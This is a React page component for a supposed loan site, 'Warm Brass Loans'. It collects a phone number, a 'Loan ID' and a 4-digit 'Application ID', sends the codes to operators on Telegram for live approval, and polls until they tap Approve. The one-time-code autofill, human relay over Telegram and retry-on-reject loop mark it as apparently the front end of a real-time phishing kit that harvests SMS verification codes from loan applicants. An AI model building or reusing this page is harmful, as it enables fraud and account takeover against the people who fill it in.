import { useEffect, useState } from "react";
import { useLocation } from "wouter";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { CheckCircle2, Phone, Hash, IdCard, ArrowLeft, XCircle, Loader2, Send } from "lucide-react";
import { Header, Footer, StepProgress } from "@/components/Layout";
import { loadApplication, saveApplication, fmt, fmt2, calcLoan } from "@/lib/application";
import { trpc } from "@/lib/trpc";

type Phase = "enter" | "sending" | "waiting" | "rejected";

export default function ApplicationIdStep() {
  const [, navigate] = useLocation();
  const [data, setData] = useState(() => loadApplication());
  const [digits, setDigits] = useState<string[]>(() => {
    const saved = (loadApplication().appId || "").padEnd(4, " ").slice(0, 4).split("");
    return saved.map((c) => (/\d/.test(c) ? c : ""));
  });
  const [appIdError, setAppIdError] = useState("");
  const [phase, setPhase] = useState<Phase>("enter");
  const [serverId, setServerId] = useState<number | undefined>(() => loadApplication().serverId);

  useEffect(() => {
    document.title = "Step 2 — Application ID | Warm Brass Loans";
    const loaded = loadApplication();
    setData(loaded);
    setServerId(loaded.serverId);
    if (loaded.appId && /^\d{4}$/.test(loaded.appId)) {
      setDigits(loaded.appId.split(""));
    }
    if (!loaded.phone || !loaded.loanId) {
      navigate("/phone");
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);

  const amount = Number(data.loanAmount) || data.calcAmount || 10000;
  const calc = calcLoan(amount, data.calcTerm || 12);
  const appId = digits.join("");

  const submitAppId = trpc.telegram.submitAppId.useMutation();
  const appIdStatus = trpc.telegram.appIdStatus.useQuery(
    { id: serverId ?? 0 },
    { enabled: phase === "waiting" && !!serverId, refetchInterval: 2000 }
  );

  useEffect(() => {
    if (phase !== "waiting") return;
    const status = appIdStatus.data?.status;
    if (status === "approved") {
      saveApplication({ ...data, appId, serverId });
      navigate("/confirmation");
    } else if (status === "rejected") {
      setPhase("rejected");
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [appIdStatus.data?.status, phase]);

  function handleDigitChange(index: number, value: string) {
    const digit = value.replace(/\D/g, "").slice(-1);
    const next = [...digits];
    next[index] = digit;
    setDigits(next);
    setAppIdError("");
    if (digit && index < 3) {
      document.getElementById(`appid-${index + 1}`)?.focus();
    }
  }

  function handleDigitKeyDown(index: number, e: React.KeyboardEvent<HTMLInputElement>) {
    if (e.key === "Backspace" && !digits[index] && index > 0) {
      document.getElementById(`appid-${index - 1}`)?.focus();
    }
  }

  function handleDigitPaste(e: React.ClipboardEvent) {
    const text = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 4);
    if (!text) return;
    e.preventDefault();
    const next = ["", "", "", ""];
    text.split("").forEach((d, i) => { next[i] = d; });
    setDigits(next);
    setAppIdError("");
    document.getElementById(`appid-${Math.min(text.length, 3)}`)?.focus();
  }

  async function handleSubmit(e: React.FormEvent) {
    e.preventDefault();
    if (appId.length !== 4) {
      setAppIdError("Please enter all 4 digits of your Application ID.");
      const emptyIdx = digits.findIndex((d) => !d);
      document.getElementById(`appid-${emptyIdx === -1 ? 0 : emptyIdx}`)?.focus();
      return;
    }
    if (appId === data.loanId) {
      setAppIdError("Your Application ID is different from your Loan ID — please enter the Application ID for Step 2.");
      return;
    }
    setAppIdError("");
    setPhase("sending");
    try {
      const id = serverId ?? data.serverId;
      if (!id) {
        setPhase("enter");
        setAppIdError("Please go back to Step 1 first, then continue here.");
        navigate("/phone");
        return;
      }
      saveApplication({ ...data, appId, serverId: id });
      const result = await submitAppId.mutateAsync({ id, appId });
      if (!result.telegram) {
        saveApplication({ ...data, appId, serverId: id });
        navigate("/confirmation");
        return;
      }
      setPhase("waiting");
    } catch (err) {
      console.error(err);
      setPhase("enter");
      setAppIdError("Could not send for approval. Please check your connection and try again.");
    }
  }

  function tryAgain() {
    setPhase("enter");
    setAppIdError("");
    setTimeout(() => document.getElementById("appid-0")?.focus(), 50);
  }

  return (
    <div className="min-h-screen bg-[#FFFFFF] text-[#111111]">
      <Header />
      <main className="mx-auto max-w-2xl px-4 py-8 sm:px-6 sm:py-12">
        <StepProgress current={2} />

        <section className="rounded-2xl border border-[#F5BFC6] bg-[#FFFFFF] p-6 shadow-sm sm:p-8">
          <div className="mb-2 flex items-center gap-3">
            <span className="flex h-12 w-12 items-center justify-center rounded-full bg-[#FCE8EB] text-[#ED1C24]">
              <IdCard className="h-6 w-6" />
            </span>
            <div>
              <p className="text-xs font-bold uppercase tracking-widest text-[#B3262D]">Step 2 of 2</p>
              <h1 className="text-2xl font-bold text-[#293F56]" style={{ fontFamily: "'Inter', system-ui, sans-serif" }}>
                Application ID
              </h1>
            </div>
          </div>

          {phase === "rejected" ? (
            <div className="mt-6">
              <div className="flex items-start gap-3 rounded-xl border border-red-200 bg-red-50 p-4">
                <XCircle className="mt-0.5 h-6 w-6 shrink-0 text-red-600" />
                <div>
                  <h2 className="font-bold text-red-800" style={{ fontFamily: "'Inter', system-ui, sans-serif" }}>Not approved</h2>
                  <p className="mt-1 text-sm leading-relaxed text-red-700">
                    Our team rejected the Application ID you sent (<strong>{appId || "—"}</strong>).
                    Please check it and try again. Remember this is your Step 2 Application ID — different from your Step 1 Loan ID (<strong>{data.loanId || "—"}</strong>).
                  </p>
                </div>
              </div>
              <div className="mt-6 flex flex-col gap-3 sm:flex-row">
                <Button type="button" size="lg" className="rounded-full bg-[#293F56] px-7 text-white hover:bg-[#344F6B]" onClick={tryAgain}>
                  Enter Application ID again
                </Button>
                <Button type="button" variant="outline" size="lg" className="rounded-full border-[#293F56] text-[#293F56]" onClick={() => navigate("/phone")}>
                  <ArrowLeft className="h-4 w-4" /> Back to Step 1
                </Button>
              </div>
            </div>
          ) : phase === "waiting" || phase === "sending" ? (
            <div className="mt-6 text-center">
              <span className="mx-auto flex h-16 w-16 items-center justify-center rounded-full bg-[#FCE8EB] text-[#ED1C24]">
                {phase === "sending" ? <Send className="h-7 w-7" /> : <Loader2 className="h-7 w-7 animate-spin" />}
              </span>
              <h2 className="mt-4 text-xl font-bold text-[#293F56]" style={{ fontFamily: "'Inter', system-ui, sans-serif" }}>
                {phase === "sending" ? "Sending to our team…" : "Waiting for approval…"}
              </h2>
              <p className="mx-auto mt-2 max-w-md text-sm leading-relaxed text-[#3D4A57]">
                {phase === "sending"
                  ? "We're sending your Application ID for review on Telegram."
                  : <>We've sent your Application ID <strong className="text-[#293F56]">{appId}</strong> to our team on Telegram with Approve / Reject buttons.
                    This page will proceed to confirmation automatically as soon as they tap <strong>Approve</strong>. Please keep this page open.</>}
              </p>
              <div className="mx-auto mt-5 max-w-sm rounded-xl bg-[#FFFFFF] px-4 py-3 text-sm text-[#3D4A57]">
                Application for <strong className="text-[#293F56]">{data.fullName || "—"}</strong> • {fmt(amount)} at {fmt2(calc.monthly)}/month
              </div>
              <p className="mt-4 text-xs text-[#8A99A8]">Checking for your approval every few seconds…</p>
              <Button type="button" variant="outline" className="mt-5 rounded-full border-[#293F56] text-[#293F56]" onClick={tryAgain}>
                <ArrowLeft className="h-4 w-4" /> Cancel / edit Application ID
              </Button>
            </div>
          ) : (
            <>
              <div className="mt-5 flex items-center gap-2 rounded-xl bg-[#FFFFFF] px-4 py-3 text-sm text-[#3D4A57]">
                <CheckCircle2 className="h-4 w-4 shrink-0 text-[#293F56]" />
                <span>Step 1 approved — phone <strong className="text-[#293F56]">{data.phone || "—"}</strong> and Loan ID <strong className="text-[#293F56]">{data.loanId || "—"}</strong> confirmed.</span>
              </div>

              <p className="mt-4 text-[15px] leading-relaxed text-[#3D4A57]">
                Now enter your <strong className="text-[#293F56]">4-digit Application ID</strong> for this step.
                This is <strong className="text-[#293F56]">different from your Loan ID</strong> ({data.loanId || "—"}) from Step 1.
                We&apos;ll send it to our team on Telegram for approval, then finish your application.
              </p>

              <dl className="mt-5 space-y-3 rounded-xl bg-[#FFFFFF] px-4 py-3 text-sm">
                <div className="flex items-center justify-between gap-4">
                  <dt className="flex items-center gap-2 text-[#5B6B7A]"><Phone className="h-4 w-4 text-[#ED1C24]" /> Phone (Step 1)</dt>
                  <dd className="font-semibold text-[#293F56]">{data.phone || "—"}</dd>
                </div>
                <div className="flex items-center justify-between gap-4">
                  <dt className="flex items-center gap-2 text-[#5B6B7A]"><Hash className="h-4 w-4 text-[#ED1C24]" /> Loan ID (Step 1)</dt>
                  <dd className="font-mono font-bold tracking-widest text-[#293F56]">{data.loanId || "—"}</dd>
                </div>
                <div className="flex justify-between gap-4">
                  <dt className="text-[#5B6B7A]">Monthly repayment (5% / month)</dt>
                  <dd className="font-semibold text-[#293F56]">{fmt2(calc.monthly)} × {data.calcTerm || 12} months</dd>
                </div>
              </dl>

              <form onSubmit={handleSubmit} noValidate className="mt-6 space-y-5">
                <div className="space-y-2">
                  <Label className="flex items-center gap-2 text-sm font-medium text-[#293F56]">
                    <IdCard className="h-4 w-4 text-[#ED1C24]" />
                    4-digit Application ID <span className="text-[#ED1C24]">*</span>
                  </Label>
                  <div className="flex items-center gap-2.5 sm:gap-3" onPaste={handleDigitPaste}>
                    {digits.map((digit, i) => (
                      <Input
                        key={i}
                        id={`appid-${i}`}
                        className="h-16 w-14 rounded-2xl border-2 border-[#F5BFC6] bg-white text-center text-2xl font-bold text-[#293F56] shadow-none focus-visible:border-[#293F56] focus-visible:ring-[#42AFC9]/40 sm:h-[4.5rem] sm:w-16 sm:text-3xl"
                        type="text"
                        inputMode="numeric"
                        autoComplete={i === 0 ? "one-time-code" : "off"}
                        maxLength={1}
                        placeholder="0"
                        value={digit}
                        onChange={(e) => handleDigitChange(i, e.target.value)}
                        onKeyDown={(e) => handleDigitKeyDown(i, e)}
                        onFocus={(e) => e.target.select()}
                        aria-label={`Application ID digit ${i + 1} of 4`}
                        autoFocus={i === 0}
                      />
                    ))}
                    <span className="ml-1 hidden text-sm text-[#8A99A8] sm:block">— 4 digits</span>
                  </div>
                  {appIdError && <p className="text-xs font-medium text-red-600">{appIdError}</p>}
                  <p className="text-xs text-[#5B6B7A]">
                    {appId.length === 0
                      ? "Type one digit in each box — it moves to the next box automatically."
                      : `${appId.length} of 4 digits entered${appId.length === 4 ? " — ready to submit." : "."}`}
                  </p>
                </div>

                <p className="text-xs text-[#5B6B7A]">
                  We&apos;ll send this Application ID to our team on Telegram for approval, then show your confirmation.
                </p>

                <div className="flex flex-col gap-3 sm:flex-row sm:items-center">
                  <Button type="submit" size="lg" className="rounded-full bg-[#293F56] px-7 text-white hover:bg-[#344F6B]">
                    Submit Application ID →
                  </Button>
                  <Button
                    type="button"
                    variant="outline"
                    className="rounded-full border-[#293F56] text-[#293F56]"
                    onClick={() => navigate("/phone")}
                  >
                    <ArrowLeft className="h-4 w-4" /> Back to Step 1 — phone &amp; Loan ID
                  </Button>
                </div>
              </form>
            </>
          )}
        </section>
      </main>
      <Footer />
    </div>
  );
}
